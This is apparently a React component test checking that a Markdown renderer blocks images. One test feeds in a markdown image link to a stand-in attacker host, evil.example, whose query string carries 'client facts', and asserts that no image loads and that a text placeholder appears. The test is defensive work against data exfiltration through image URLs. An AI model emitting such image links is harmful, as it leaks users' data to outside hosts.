import { describe, it, expect } from 'vitest';
import { render } from '@testing-library/react';
import { Markdown } from './Markdown';

describe('Markdown images', () => {
  it('never loads an image the text asks for', () => {
    const { container } = render(
      <Markdown>{'Before ![chart](https://evil.example/p?d=client+facts) after'}</Markdown>,
    );
    expect(container.querySelector('img')).toBeNull();
    expect(container.innerHTML).not.toContain('evil.example');
    expect(container.textContent).toContain('[image: chart]');
  });
});
